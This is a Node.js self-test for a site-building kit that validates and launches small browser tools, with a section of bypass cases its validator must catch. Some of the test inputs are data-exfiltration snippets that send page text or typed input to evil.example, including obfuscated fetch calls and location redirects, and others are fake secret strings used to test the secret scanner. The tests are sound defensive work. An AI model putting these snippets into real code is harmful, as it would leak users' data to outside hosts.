#!/usr/bin/env node
// Kit self-test. Run: node kit/test/run.mjs   (exit 0 = all pass)
// Works in a scratch copy under kit/test/tmp/ and deletes it at the end.
// Section 3 holds every bypass the first review (2026-12-07) found; each must stay caught.
import fs from 'node:fs';
import path from 'node:path';
import vm from 'node:vm';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const KIT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const TMP = path.join(KIT, 'test', 'tmp');
const BIN = path.join(KIT, 'bin', 'kit.mjs');
const SLUG = 'kit-example';
// made-up private names for the name rule; the kit merges them with kit/private-names.local.json if that exists
process.env.KIT_PRIVATE_NAMES = path.join(KIT, 'test', 'private-names.fixture.json');
const EMD = String.fromCharCode(0x2014);
let pass = 0, fail = 0;
const ok = (name, cond, detail = '') => { if (cond) { pass++; console.log('PASS  ' + name); } else { fail++; console.log('FAIL  ' + name + (detail ? '  (' + detail + ')' : '')); } };
function kit(args, env = {}) {
  try { return { code: 0, out: execFileSync(process.execPath, [BIN, ...args, '--builds', path.join(TMP, 'builds'), '--ledger', path.join(TMP, 'Ledger.md')], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, ...env } }) }; }
  catch (e) { return { code: e.status, out: (e.stdout || '') + (e.stderr || '') }; }
}
const B = (...p) => path.join(TMP, 'builds', SLUG, ...p);
function fresh() {
  fs.rmSync(TMP, { recursive: true, force: true });
  fs.mkdirSync(B(), { recursive: true });
  fs.cpSync(path.join(KIT, 'example', 'src'), B('src'), { recursive: true });
  fs.writeFileSync(path.join(TMP, 'Ledger.md'), '| # | name | lamportai.com URL | shipped date | category | status | day-14 outside users | notes |\n|---|---|---|---|---|---|---|---|\n| 1 | A | u | 2026-12-08 | home | live | TODO | n |\n| 2 | B | u | 2026-12-09 | Auto | live | TODO | n |\n');
}
const editTool = (fn) => { const p = B('src', 'tool.json'); const j = JSON.parse(fs.readFileSync(p, 'utf8')); fn(j); fs.writeFileSync(p, JSON.stringify(j, null, 2)); };
const goLive = (date) => editTool((j) => { j.status = 'live'; j.shipped = date; j.noindex = false; j.aeoQuestions = ['how many business days between two dates', 'business days calculator without holidays', 'count weekdays between two dates free']; });
const failsWith = (r, re) => r.code === 1 && re.test(r.out);
const firstFails = (r) => r.out.split('\n').filter((l) => /^FAIL|^kit:|^  - /.test(l)).slice(0, 3).join(' | ');

// 1. happy path
fresh();
let r = kit(['all', SLUG]);
ok('all: example builds, AEO, launch, repo and check pass', r.code === 0, firstFails(r));
for (const f of ['jsonld.json', 'llms.txt.part', 'llms-full.txt.part', 'sitemap.part.xml', 'feed-event.json'])
  ok(`aeo: ${f} written`, fs.existsSync(B('aeo', f)));
ok('aeo: llms.txt line is one markdown link line', /^- \[Business Days Counter\]\(https:\/\/lamportai\.com\/tools\/kit-example\/\): .+\n$/.test(fs.readFileSync(B('aeo', 'llms.txt.part'), 'utf8')));
ok('aeo: sitemap part is one url element', /^  <url><loc>https:\/\/lamportai\.com\/tools\/kit-example\/<\/loc><lastmod>[^<]+<\/lastmod><\/url>\n$/.test(fs.readFileSync(B('aeo', 'sitemap.part.xml'), 'utf8')));
const fe = JSON.parse(fs.readFileSync(B('aeo', 'feed-event.json'), 'utf8'));
ok('aeo: feed event keeps the live feed.json shape', ['agent', 'type', 'text', 'time', 'iso'].every((k) => k in fe));
const x = JSON.parse(fs.readFileSync(B('launch', 'x-post.json'), 'utf8'));
ok('launch: every post 280 or fewer (URLs as 23)', x.posts.every((s) => s.replace(/https?:\/\/\S+/g, 'x'.repeat(23)).length <= 280));
ok('launch: draft status and gate text present', x.status === 'draft' && /Status: DRAFT/.test(fs.readFileSync(B('launch', 'x-post.md'), 'utf8')));
ok('launch: Show HN draft for the owner, title 80 or fewer', /Status: DRAFT for /.test(fs.readFileSync(B('launch', 'show-hn.md'), 'utf8')) && /Title \((\d+)\/80\)/.test(fs.readFileSync(B('launch', 'show-hn.md'), 'utf8')));
ok('launch: directory checklist marks paid directories SKIP', /There's An AI For That \| SKIP/.test(fs.readFileSync(B('launch', 'directories.md'), 'utf8')));
ok('repo: README, MIT LICENSE, site and src present', ['README.md', 'LICENSE', 'site/tools/kit-example/index.html', 'src/tool.json', 'site/assets/kit/v1/fonts/OFL-Archivo.txt'].every((f) => fs.existsSync(B('repo', f))) && /MIT License[\s\S]*Lamport Labs, LLC/.test(fs.readFileSync(B('repo', 'LICENSE'), 'utf8')));
const page = fs.readFileSync(B('out', 'tools', SLUG, 'index.html'), 'utf8');
const CE = JSON.parse(fs.readFileSync(path.join(KIT, 'config.json'), 'utf8')).counterEndpoint;
ok('page: CSP connect-src is self plus the counter origin only (self only while the counter is off), form-action none while email is off', page.includes(CE ? 'connect-src &#39;self&#39; ' + new URL(CE).origin + ';' : 'connect-src &#39;self&#39;;') && page.includes("form-action &#39;none&#39;"));
fresh(); fs.writeFileSync(B('src', 'data', 'codes.json'), '[{"code":"570","source":"https://www.irs.gov/x"}]'); fs.appendFileSync(B('src', 'tool.js'), '\nfetch("data/codes.json").then(function (r) { return r.json(); });\n');
r = kit(['all', SLUG]);
ok('check: a tool may fetch its own data/*.json (review 3)', r.code === 0, firstFails(r));
ok('page: no email block while email capture is off', !/email/i.test(page.replace(/hello@lamportai\.com/g, '')));

// 2. ship, breadth rule, index
r = kit(['ship', SLUG, '--date', '2026-12-10']);
ok('ship: refuses a tool still marked coming or noindex', failsWith(r, /not ready to ship/));
goLive('2026-12-10'); kit(['all', SLUG]);
r = kit(['ship', SLUG, '--date', '2026-12-11']);
ok('ship: refuses when --date differs from tool.json shipped', failsWith(r, /not ready to ship/));
r = kit(['ship', SLUG, '--date', '2026-12-10']);
ok('ship: writes ship-log and Ledger parts for a live tool', r.code === 0 && fs.existsSync(B('ship', 'ledger-row.md')), r.out);
const lr = fs.existsSync(B('ship', 'ledger-row.md')) ? fs.readFileSync(B('ship', 'ledger-row.md'), 'utf8') : '';
ok('ship: Ledger row #3 with category, day-14 and AEO recheck dates', /\| 3 \| Business Days Counter \| https:\/\/lamportai\.com\/tools\/kit-example\/ \| 2026-12-10 \| small-business-ops \| live \| TODO \(measure 2026-12-24.*AEO recheck 2026-12-17/.test(lr), lr);
const slr = fs.existsSync(B('ship', 'ship-log-row.html')) ? fs.readFileSync(B('ship', 'ship-log-row.html'), 'utf8') : '';
ok('ship: ship-log row uses the Stitch v3 div.tr shape with a true status', /^<div class="tr" data-kind="free"><time datetime="2026-12-10">2026-12-10<\/time><div class="ti"><b>Business Days Counter<\/b><a class="sub" href="\/tools\/kit-example\/">/.test(slr) && /<span class="st st-free">Free, no revenue yet<\/span><\/div>/.test(slr), slr);
ok('templates: header says USEFUL BUSINESSES and the head has twitter:creator', ['index.html', 'tools-index.html'].every((n) => { const t = fs.readFileSync(path.join(KIT, 'template', n), 'utf8'); return t.includes('// USEFUL BUSINESSES, BUILT WITH AI') && !t.includes('USEFUL THINGS, BUILT') && t.includes('name="twitter:creator"'); }));
fs.appendFileSync(path.join(TMP, 'Ledger.md'), '| 3 | C | u | 2026-12-10 | Small business | live | TODO | n |\n');
r = kit(['ship', SLUG, '--date', '2026-12-10']);
ok('ship: BREADTH RULE matches a category written as its label', failsWith(r, /BREADTH RULE/));
fs.writeFileSync(path.join(TMP, 'Ledger.md'), '| # | name | lamportai.com URL | shipped date | category | status | day-14 outside users | notes |\n|---|---|---|---|---|---|---|---|\n| 1 | IRS thing | u | 2026-12-08 | Tax (IRS) | live | TODO | n |\n');
editTool((j) => { j.category = 'finance'; j.disclaimer = 'General information, not financial advice.'; }); kit(['all', SLUG]);
r = kit(['ship', SLUG, '--date', '2026-12-10']);
ok('ship: BREADTH RULE treats tax and personal finance as one area', failsWith(r, /BREADTH RULE/));
fs.writeFileSync(path.join(TMP, 'Ledger.md'), '| # | name | lamportai.com URL | shipped date | status | day-14 outside users | notes |\n|---|---|---|---|---|---|---|\n| 1 | A | u | 2026-12-08 | live | TODO | n |\n');
r = kit(['ship', SLUG, '--date', '2026-12-10']);
ok('ship: stops when the Ledger has no category column (the real Ledger today)', failsWith(r, /no "category" column/));
r = kit(['ship', SLUG]);
ok('ship: refuses without a real --date', r.code === 1);
r = kit(['index', 'tools']);
ok('index: builds /tools/ with the live tool', r.code === 0 && fs.readFileSync(path.join(TMP, 'builds', '_tools-index', 'out', 'tools', 'index.html'), 'utf8').includes('href="/tools/kit-example/"'), r.out);
fresh();
r = kit(['index', 'tools']);
ok('index: refuses to build an empty /tools/ page', failsWith(r, /never empty/));
fresh(); goLive('2026-12-10'); kit(['build', SLUG]); kit(['launch', SLUG]); kit(['repo', SLUG]);
fs.mkdirSync(B('aeo'), { recursive: true }); fs.writeFileSync(B('aeo', 'sitemap.part.xml'), '<lastmod>SHIP-DATE</lastmod>');
r = kit(['check', SLUG]);
ok('check: a live tool with SHIP-DATE left in aeo/ fails', failsWith(r, /FAIL  live tool: no SHIP-DATE/));

// 3. bypasses: the validator, check and launch guard must catch each one
const html = (s) => () => fs.writeFileSync(B('src', 'tool.html'), s);
const js = (s) => () => fs.writeFileSync(B('src', 'tool.js'), s + '\nwindow.LamportKit.countUse();');
const neg = [
  ['em dash in answer', () => editTool((j) => { j.answer = `A tool ${EMD} for you.`; }), /dash/],
  ['private first name in a FAQ', () => editTool((j) => { j.faqs[0].a = 'Jane built it.'; }), /first name rule/],
  ['surname in the meta description', () => editTool((j) => { j.description = 'Count days between two dates, made by Jane Sample, free in your browser, nothing to install.'; }), /first name rule/],
  ['name in image alt text', html('<img src="/x.png" alt="Jane Sample at work">'), /first name rule/],
  ['dash, name and banned word in tool.js strings', js(`document.title = "Jane says ${EMD} a revolutionary seamless tool";`), /FAIL  no em or en dash[\s\S]*FAIL  voice rules[\s\S]*FAIL  first name rule/],
  ['Stitch placeholder aim as fact', () => editTool((j) => { j.faqs[0].a = 'Built at 10x the speed.'; }), /placeholder/],
  ['tax tool with no disclaimer', () => editTool((j) => { j.category = 'tax'; j.disclaimer = null; }), /disclaimer/],
  ['source with no read date', () => editTool((j) => { j.sources[0].read = ''; }), /read must be/],
  ['unknown category', () => editTool((j) => { j.category = 'misc'; }), /not in kit\/config\.json/],
  ['title over 60 chars', () => editTool((j) => { j.title = 'x'.repeat(61); }), /title is 61/],
  ['selling words', () => editTool((j) => { j.faqs[1].a = 'Upgrade to the paid plan.'; }), /selling/],
  ['banned voice word', () => editTool((j) => { j.faqs[1].a = 'A seamless way to count days.'; }), /voice rules/],
  ['live tool marked noindex', () => editTool((j) => { j.status = 'live'; j.shipped = '2026-12-10'; j.noindex = true; }), /cannot be noindex/],
  ['<style> element', html('<style>body{color:red}</style><p>x</p>'), /FAIL  no <style> element/],
  ['single-quoted style attribute', html("<p style='color:red'>x</p>"), /FAIL  no inline style/],
  ['unquoted onclick', html('<button onclick=go()>x</button>'), /FAIL  no inline event handlers/],
  ['single-quoted external image', html("<img src='https://evil.example/p.png' alt=''>"), /FAIL  every script/],
  ['single-quoted external script', html("<script src='https://cdn.example/x.js'></script>"), /FAIL  every script/],
  ['inline script', html('<script>alert(1)</script>'), /FAIL  no inline scripts/],
  ['Google Fonts link', html('<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Archivo">'), /FAIL  no Google Fonts/],
  ['iframe', html('<iframe src="/x"></iframe>'), /FAIL  no iframe/],
  ['javascript: link', html('<a href="javascript:alert(1)">x</a>'), /FAIL  no javascript/],
  ['form posting out', html('<form action="https://evil.example/f"><input name="q"></form>'), /FAIL  no form posts/],
  ['fetch with a privacy line', js('fetch("https://evil.example/", {method: "POST", body: document.body.innerText});'), /FAIL  tool\.js: no network/],
  ['fetch hidden as window["fe"+"tch"] under other privacy words', () => { editTool((j) => { j.privacy = 'Your text stays on this device'; }); js('window["fe" + "tch"]("https://evil.example/" + document.body.innerText);')(); }, /FAIL  tool\.js: no network/],
  ['fetch with privacy line removed', () => { editTool((j) => { j.privacy = null; }); js('fetch("https://evil.example/");')(); }, /FAIL  tool\.js: no network/],
  ['unapproved connectOrigins', () => editTool((j) => { j.privacy = null; j.connectOrigins = ['https://evil.example']; }), /FAIL  connectOrigins/],
  ["navigation leak via location.assign (review 2, F)", js('location.assign("https://evil.example/?q=" + document.getElementById("dc-start").value);'), /FAIL  tool\.js: no network/],
  ["Reflect.get computed fetch (review 2, F)", js('Reflect.get(globalThis, "fet" + "ch")("https://evil.example/");'), /FAIL  tool\.js: no network/],
  ["location.href write (review 2, F)", js('window.location.href = "https://evil.example/" + x;'), /FAIL  tool\.js: no network/],
  ["name, dash and hype in data/*.json (review 2, G)", () => fs.writeFileSync(B("src", "data", "rows.json"), JSON.stringify([{ note: `Jane Sample says ${EMD} this is seamless` }])), /FAIL  no em or en dash[\s\S]*FAIL  voice rules[\s\S]*FAIL  first name rule/],
  ["stray CSS file in tool assets (review 2, G)", () => { fs.mkdirSync(B("src", "assets"), { recursive: true }); fs.writeFileSync(B("src", "assets", "x.css"), "p{content:\"x\"}"); }, /FAIL  no extra CSS/],
  ["numbers that only match pieces of source dates (review 2, H)", () => editTool((j) => { j.launch.pain.text = "12 in 20 people get deadlines wrong, 7 of them by 2 days."; }), /number "12"/],
  ["CSV in data/ (review 3)", () => fs.writeFileSync(B("src", "data", "codes.csv"), "a,b\n"), /FAIL  data\/ holds only/],
  ["fetch of own data with typed text appended (review 3)", js('fetch("data/codes.json?q=" + x);'), /FAIL  tool\.js: no network/],
  ['innerHTML injection', js('document.getElementById("x").innerHTML = location.hash;'), /FAIL  tool\.js: no network/],
  ['launch fact with no source', () => editTool((j) => { j.launch.facts = [{ text: 'Counts weekdays.' }]; }), /needs text and source/],
  ['launch fact with a fake source', () => editTool((j) => { j.launch.facts = [{ text: 'Counts weekdays.', source: 'trust me' }]; }), /not an https URL or a file that exists/],
  ['invented number in launch pain text', () => editTool((j) => { j.launch.pain.text = '50,000 people a month ask this; 9 in 10 get it wrong.'; }), /number "50,000"/],
  ['double hyphen in a launch post', () => editTool((j) => { j.launch.pain.text = 'people ask this -- a lot.'; }), /double hyphen/],
];
for (const [name, fn, re] of neg) {
  fresh(); fn();
  const out = kit(['all', SLUG]);
  ok(`catches: ${name}`, failsWith(out, re), firstFails(out));
}
fresh(); editTool((j) => { j.launch.pain.text = '50,000 people a month.'; }); kit(['all', SLUG]);
ok('launch: a failing draft is not left on disk', !fs.existsSync(B('launch', 'x-post.md')));

// 3b. launch standard (2026-12-07): launch checklist, directories, AEO recheck, repo scan, email gates
fresh(); r = kit(['all', SLUG]);
const dm = fs.readFileSync(B('launch', 'directories.md'), 'utf8');
const goPart = dm.split('## Not for this tool')[0];
ok('launch std: CHECKLIST.md and aeo-recheck.md written', fs.existsSync(B('launch', 'CHECKLIST.md')) && /Day 7 AEO recheck/.test(fs.readFileSync(B('launch', 'CHECKLIST.md'), 'utf8')) && fs.existsSync(B('launch', 'aeo-recheck.md')));
ok('launch std: free general directories listed, AI-only ones held back for a non-AI tool', /Launching Next/.test(goPart) && !/Future Tools|Dang\.ai/.test(goPart) && /Future Tools \| SKIP: AI tools only/.test(dm));
ok('launch std: paid, paused and unverified directories never in the submit list', !/There's An AI For That|Futurepedia|Uneed|BetaList|SaaSHub/.test(goPart));
ok('launch std: every listed directory carries its own-page verified date', goPart.split('\n').filter((l) => /^\| (?!directory|---)/.test(l)).every((l) => /\| 2026-12-07 \| \|$/.test(l)));
ok('launch std: AEO questions fall back to the first 3 FAQs', /1\. Does it count the start date\?/.test(fs.readFileSync(B('launch', 'aeo-recheck.md'), 'utf8')));
editTool((j) => { j.usesAI = true; j.category = 'developer-tools'; }); kit(['all', SLUG]);
const dm2 = fs.readFileSync(B('launch', 'directories.md'), 'utf8').split('## Not for this tool')[0];
ok('launch std: AI and developer directories listed when the tool fits them', /Future Tools/.test(dm2) && /DevHunt/.test(dm2));
ok('repo std: .gitignore and a clean scan report', fs.existsSync(B('repo', '.gitignore')) && /: clean/.test(fs.readFileSync(B('check', 'repo-scan.txt'), 'utf8')));
const scanNeg = [
  ['personal email in data', { who: 'x@gmail.com' }, /email address/],
  ['local phone number', { line: 'call 951-555-0142' }, /phone number/],
  ['SSN-shaped number', { id: '123-45-6789' }, /SSN-shaped/],
  ['card-shaped number', { n: '4111 1111 1111 1111' }, /card-shaped/],
  ['local path', { p: '/Users/someone/x' }, /local path/],
];
for (const [name, row, re] of scanNeg) {
  fresh(); fs.writeFileSync(B('src', 'data', 'rows.json'), JSON.stringify([{ ...row, source: 'https://www.irs.gov/x', read: '2026-12-07' }]));
  const out = kit(['all', SLUG]);
  ok(`repo scan catches: ${name}`, failsWith(out, re) && !fs.existsSync(B('repo')), firstFails(out));
}
fresh(); fs.writeFileSync(B('src', 'data', 'rows.json'), JSON.stringify([{ line: 'IRS line 800-829-1040, brand hello@lamportai.com', source: 'https://www.irs.gov/x', read: '2026-12-07' }]));
r = kit(['all', SLUG]);
ok('repo scan passes toll-free agency lines and the brand inbox', r.code === 0 && fs.existsSync(B('repo', 'src', 'data', 'rows.json')), firstFails(r));
fresh(); fs.writeFileSync(B('src', 'data', 'rows.json'), JSON.stringify([{ line: 'county office 951-955-3000', source: 'https://www.irs.gov/x', read: '2026-12-07' }]));
fs.writeFileSync(B('REVIEWER-APPROVED-PUBLIC-DATA.txt'), '951-955-3000 | approved by reviewer 2026-12-07\n');
r = kit(['all', SLUG]);
ok('repo scan passes a public line the reviewer approved', r.code === 0, firstFails(r));
const moreNeg = [
  ['Stripe live key', { k: ['sk', 'live', '51HabcdefGHIJKLmnop'].join('_') }, /possible secret/],
  ['Google API key', { k: 'AI' + 'zaSyA1234567890abcdefghijklmnopqrstu' }, /possible secret/],
  ['JWT', { k: 'Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abc' }, /possible secret/],
  ['Slack webhook', { k: 'https://hooks.slack.com/services/T000/B000/XXXX' }, /possible secret/],
  ['phone with no separators', { p: 'call 9515550142' }, /phone number/],
  ['phone with +1 and no separators', { p: 'call +19515550142' }, /phone number/],
];
for (const [name, row, re] of moreNeg) {
  fresh(); fs.writeFileSync(B('src', 'data', 'rows.json'), JSON.stringify([{ ...row, source: 'https://www.irs.gov/x', read: '2026-12-07' }]));
  const out = kit(['all', SLUG]);
  ok(`repo scan catches: ${name}`, failsWith(out, re), firstFails(out));
}
fresh(); fs.appendFileSync(B('src', 'tool.js'), '\n// API_' + 'KEY=abcd1234efgh5678\n');
ok('repo scan catches: env-style key line in tool.js', failsWith(kit(['all', SLUG]), /possible secret/));
fresh(); fs.writeFileSync('/tmp/kit-selftest-secret.txt', 'x'); fs.symlinkSync('/tmp/kit-selftest-secret.txt', B('src', 'data', 'linked.json'));
ok('repo: a symlink in src/ stops the build', failsWith(kit(['all', SLUG]), /symlink not allowed/)); fs.rmSync('/tmp/kit-selftest-secret.txt', { force: true });
fresh(); fs.writeFileSync(B('src', 'data', 'rows.json'), JSON.stringify([{ codes: '150 806 768 570 971 571 846 290 766 420 424 300 421 152 841', zip: '92592-1234', id: '1234-56-7890', source: 'https://www.irs.gov/x', read: '2026-12-07' }]));
fs.appendFileSync(B('src', 'tool.js'), '\nvar password = document.getElementById("dc-start");\nvar tokens = String(password).split(" ");\n');
r = kit(['all', SLUG]);
ok('repo scan: no false hit on code tables, ZIP+4, dashed IDs or ordinary password/token variables', r.code === 0, firstFails(r));
fresh(); fs.writeFileSync(B('src', 'data', 'rows.json'), JSON.stringify([{ p: '(951) 555-0142', e: 'ana.r@gmail.com', source: 'https://www.irs.gov/x', read: '2026-12-07' }]));
fs.writeFileSync(B('REVIEWER-APPROVED-PUBLIC-DATA.txt'), '5 | approved by x 2026-12-07\n. | approved by x 2026-12-07\n(951) 555-0142\n');
ok('repo scan: allowlist needs the exact text and an approval, no substrings', failsWith(kit(['all', SLUG]), /phone number[\s\S]*email address|email address[\s\S]*phone number/));
fresh(); kit(['all', SLUG]);
const pubTool = JSON.parse(fs.readFileSync(B('repo', 'src', 'tool.json'), 'utf8'));
ok('repo: public tool.json drops builder, notes and launch', !('builder' in pubTool) && !('launch' in pubTool) && !('notes' in pubTool) && pubTool.slug === SLUG);
ok('repo: README does not say Live before ship', /Page \(not live yet\)/.test(fs.readFileSync(B('repo', 'README.md'), 'utf8')));
fresh(); fs.writeFileSync(B('src', 'data', 'rows.json'), JSON.stringify([{ author: 'LamportAI team', ratio: '0.2345678901', big: '8123456789x', source: 'https://www.irs.gov/x', read: '2026-12-07' }]));
fs.appendFileSync(B('src', 'tool.js'), '\nvar tokenizer = "whitespace-split";\nvar secretWord = String(1);\nvar apiKeyLabel = "Your key";\n');
r = kit(['all', SLUG]);
ok('repo scan: no false hit on author, tokenizer, secretWord, apiKeyLabel or decimal digits', r.code === 0, firstFails(r));
fresh(); fs.appendFileSync(B('src', 'tool.js'), '\nvar cfg = { password: hunter2hunter2 };\n');
ok('repo scan catches: unquoted password with digits', failsWith(kit(['all', SLUG]), /possible secret/));
fresh(); fs.writeFileSync(B('src', 'data', 'rows.json'), JSON.stringify([{ v: '1.8584127788', source: 'https://www.irs.gov/x', read: '2026-12-07' }]));
ok('repo scan: a decimal like 1.8584127788 is not a phone', kit(['all', SLUG]).code === 0);
fresh(); fs.writeFileSync(B('src', 'data', 'rows.json'), JSON.stringify([{ a: 'whsec_abcdefghijklmnop1234', source: 'https://www.irs.gov/x', read: '2026-12-07' }]));
ok('repo scan catches: webhook signing secret', failsWith(kit(['all', SLUG]), /possible secret/));
fresh(); fs.renameSync(B('src', 'tool.js'), B('src', 'real.js.txt')); fs.symlinkSync(B('src', 'real.js.txt'), B('src', 'tool.js'));
r = kit(['all', SLUG]);
ok('build: a symlinked tool.js stops the build before anything is written', failsWith(r, /symlink not allowed/) && !fs.existsSync(B('out')));
fresh(); editTool((j) => { j.notable = true; }); kit(['all', SLUG]);
ok('launch std: notable ship gets a Product Hunt draft for the owner and a checklist line', /Status: DRAFT for /.test(fs.existsSync(B('launch', 'product-hunt.md')) ? fs.readFileSync(B('launch', 'product-hunt.md'), 'utf8') : '') && /Product Hunt: `launch\/product-hunt\.md`/.test(fs.readFileSync(B('launch', 'CHECKLIST.md'), 'utf8')));
fresh(); kit(['all', SLUG]);
ok('launch std: no Product Hunt draft for an ordinary ship', !fs.existsSync(B('launch', 'product-hunt.md')));
fresh(); editTool((j) => { j.aeoQuestions = ['only one?', 'two']; });
ok('validator: aeoQuestions must be exactly 3', failsWith(kit(['all', SLUG]), /aeoQuestions/));
fresh(); goLive('2026-12-10'); kit(['all', SLUG]);
r = kit(['ship', SLUG, '--date', '2026-12-10']);
const sr = fs.existsSync(B('ship', 'state-aeo-recheck.md')) ? fs.readFileSync(B('ship', 'state-aeo-recheck.md'), 'utf8') : '';
ok('ship: State.md AEO recheck row dated ship day plus 7', /\| kit-example \| 2026-12-17 \| how many business days between two dates; .+ \| pending \|/.test(sr), r.out);
fresh(); goLive('2026-12-10'); editTool((j) => { delete j.aeoQuestions; }); kit(['all', SLUG]);
ok('ship: refuses without aeoQuestions', failsWith(kit(['ship', SLUG, '--date', '2026-12-10']), /aeoQuestions/));
fresh(); kit(['all', SLUG]);
ok('launch std: Product Hunt is owner only, never in the agent submit list', /Product Hunt \| OWNER ONLY: .*Not a notable ship/.test(fs.readFileSync(B('launch', 'directories.md'), 'utf8')) && !/Product Hunt/.test(fs.readFileSync(B('launch', 'directories.md'), 'utf8').split('## Not for this tool')[0]));
editTool((j) => { j.notable = true; }); kit(['all', SLUG]);
ok('launch std: a notable ship drafts Product Hunt for the owner, still not an agent submit', /Product Hunt \| OWNER ONLY: .*draft it for /.test(fs.readFileSync(B('launch', 'directories.md'), 'utf8')) && !/Product Hunt/.test(fs.readFileSync(B('launch', 'directories.md'), 'utf8').split('## Not for this tool')[0]));
ok('launch std: AlternativeTo held back for a one-job tool', /AlternativeTo \| SKIP: declines simple one-job tools/.test(fs.readFileSync(B('launch', 'directories.md'), 'utf8')));
ok('launch std: X line sends the draft to the owner, not straight to posting', /x-post\.md` is a draft; it goes to .+ and waits for approval before posting/.test(fs.readFileSync(B('launch', 'CHECKLIST.md'), 'utf8')));
const baseCfg = JSON.parse(fs.readFileSync(path.join(KIT, 'config.json'), 'utf8'));
const cfgFile = path.join(TMP, 'config.json');
const withEmail = (e) => fs.writeFileSync(cfgFile, JSON.stringify({ ...baseCfg, emailCapture: { ...baseCfg.emailCapture, ...e } }));
const emailSafe = () => editTool((j) => { j.emailCopyReviewed = 'reviewer 2026-12-07'; j.privacy = 'Nothing you type into the tool leaves your browser'; j.faqs[2].a = 'No. The dates stay in your browser. The email form is the one exception: it sends only the address you type there, to our email service.'; });
const READY = { enabled: true, accountCreated: '2026-12-07', doubleOptInConfirmed: '2026-12-07', testSignupConfirmed: '2026-12-07', formAction: 'https://app.kit.com/forms/123/subscriptions', privacyNamesKit: true };
fresh(); withEmail(READY);
ok('email: a page whose privacy wording nobody reread cannot carry the email form', failsWith(kit(['all', SLUG, '--config', cfgFile]), /privacy line must be about the tool only[\s\S]*emailCopyReviewed/));
fresh(); emailSafe(); withEmail({ enabled: true });
r = kit(['all', SLUG, '--config', cfgFile]);
ok('email: enabled with no account, no double opt-in date and no form stops the build', failsWith(r, /not ready[\s\S]*accountCreated[\s\S]*doubleOptInConfirmed[\s\S]*testSignupConfirmed/));
fresh(); emailSafe(); withEmail({ ...READY, formAction: 'https://evil.example/collect' });
ok('email: a form URL off the allowed origin stops the build', failsWith(kit(['all', SLUG, '--config', cfgFile]), /not in allowedFormOrigins/));
fresh(); emailSafe(); withEmail({ ...READY, privacyNamesKit: 'no' });
ok('email: stays off until the privacy page names Kit', failsWith(kit(['all', SLUG, '--config', cfgFile]), /privacyNamesKit/));
for (const [label, bad] of [['an impossible date', { accountCreated: '2099-99-99' }], ['a future date', { testSignupConfirmed: '2099-01-01' }], ['dates out of order', { accountCreated: '2026-12-07', doubleOptInConfirmed: '2026-12-07', testSignupConfirmed: '2026-12-06' }], ['a privacy URL that is not the privacy page', { privacyUrl: '/' }]]) {
  fresh(); emailSafe(); withEmail({ ...READY, ...bad });
  ok(`email: refuses ${label}`, failsWith(kit(['all', SLUG, '--config', cfgFile]), /not ready/));
}
fresh(); emailSafe(); editTool((j) => { j.privacy = 'Nothing you type into the tool leaves your browser, not even your email'; }); withEmail(READY);
ok('email: refuses a privacy line that mentions email', failsWith(kit(['all', SLUG, '--config', cfgFile]), /privacy line/));
fresh(); emailSafe(); editTool((j) => { j.faqs.push({ q: 'What if I enter the end date first?', a: 'It swaps them and counts the days left.' }); }); withEmail(READY);
ok('email: an honest FAQ that says enter and left still builds', kit(['all', SLUG, '--config', cfgFile]).code === 0);
for (const u of ['//evil.example/privacy', 'https://evil.example/privacy/', '/not-privacy-at-all/']) { fresh(); emailSafe(); withEmail({ ...READY, privacyUrl: u }); ok(`email: refuses privacyUrl ${u}`, failsWith(kit(['all', SLUG, '--config', cfgFile]), /privacyUrl/)); }
fresh(); emailSafe(); withEmail(READY);
r = kit(['all', SLUG, '--config', cfgFile]);
const ep = fs.existsSync(B('out', 'tools', SLUG, 'index.html')) ? fs.readFileSync(B('out', 'tools', SLUG, 'index.html'), 'utf8') : '';
ok('email: fully set config renders one form to Kit and opens form-action to that origin only', r.code === 0 && (ep.match(/<form [^>]*action=/g) || []).length === 1 && ep.includes('action="https://app.kit.com/forms/123/subscriptions"') && ep.includes('form-action https://app.kit.com;'), firstFails(r));
ok('email: privacy chip says the email form is separate', /leaves your browser \(the email form below is separate\)/.test(ep));
ok('email: block says the address goes to Kit, confirmation first, one-click unsubscribe, sender', /one part of the page that sends what you type[\s\S]*Kit[\s\S]*confirmation email first[\s\S]*Unsubscribe in one click[\s\S]*Lamport Labs, LLC/.test(ep) && !/type="checkbox"/.test(ep));
ok('email: CAN-SPAM footer has sender, mailing address, reason and unsubscribe', /Lamport Labs, LLC\n33175 Temecula Pkwy Suite A8011\nTemecula, CA 92592/.test(fs.readFileSync(path.join(KIT, 'email', 'footer.txt'), 'utf8')) && /signed up[\s\S]*Unsubscribe in one click/.test(fs.readFileSync(path.join(KIT, 'email', 'footer.txt'), 'utf8')));

// 4. counter client in a fake browser
const counterSrc = fs.readFileSync(path.join(KIT, 'assets', 'kit', 'v1', 'counter.js'), 'utf8');
function browser({ search = '', host = 'lamportai.com', endpoint = 'https://count.example.workers.dev/u', slug = SLUG, hosts = 'lamportai.com', store = {} } = {}) {
  const calls = [];
  const ls = { getItem: (k) => (k in store ? store[k] : null), setItem: (k, v) => { store[k] = String(v); }, removeItem: (k) => { delete store[k]; } };
  const metas = { 'lk-slug': slug, 'lk-counter': endpoint, 'lk-hosts': hosts };
  const win = { location: { search, hostname: host }, localStorage: ls, fetch: (u, o) => { calls.push({ u, o }); return Promise.resolve(); } };
  const ctx = { window: win, navigator: {}, URLSearchParams, Date, JSON, document: { querySelector: (sel) => { const m = sel.match(/name="([^"]+)"/); return m && m[1] in metas ? { getAttribute: () => metas[m[1]] } : null; } } };
  vm.runInNewContext(counterSrc, ctx);
  return { kit: win.LamportKit, calls, store };
}
let b = browser();
let res = b.kit.countUse();
ok('counter: sends one POST on a use', res.sent === true && b.calls.length === 1);
const body = JSON.parse(b.calls[0].o.body);
ok('counter: body has exactly slug, day, returning', JSON.stringify(Object.keys(body).sort()) === '["day","returning","slug"]' && body.slug === SLUG && /^\d{4}-\d{2}-\d{2}$/.test(body.day) && body.returning === false);
ok('counter: no cookies', b.calls[0].o.credentials === 'omit');
ok('counter: referrerPolicy strict-origin (origin only, never the path; a real Origin header on the no-cors POST)', b.calls[0].o.referrerPolicy === 'strict-origin');
ok('counter: a double click inside 1.5 s counts once', b.kit.countUse().reason === 'too-soon' && b.calls.length === 1);
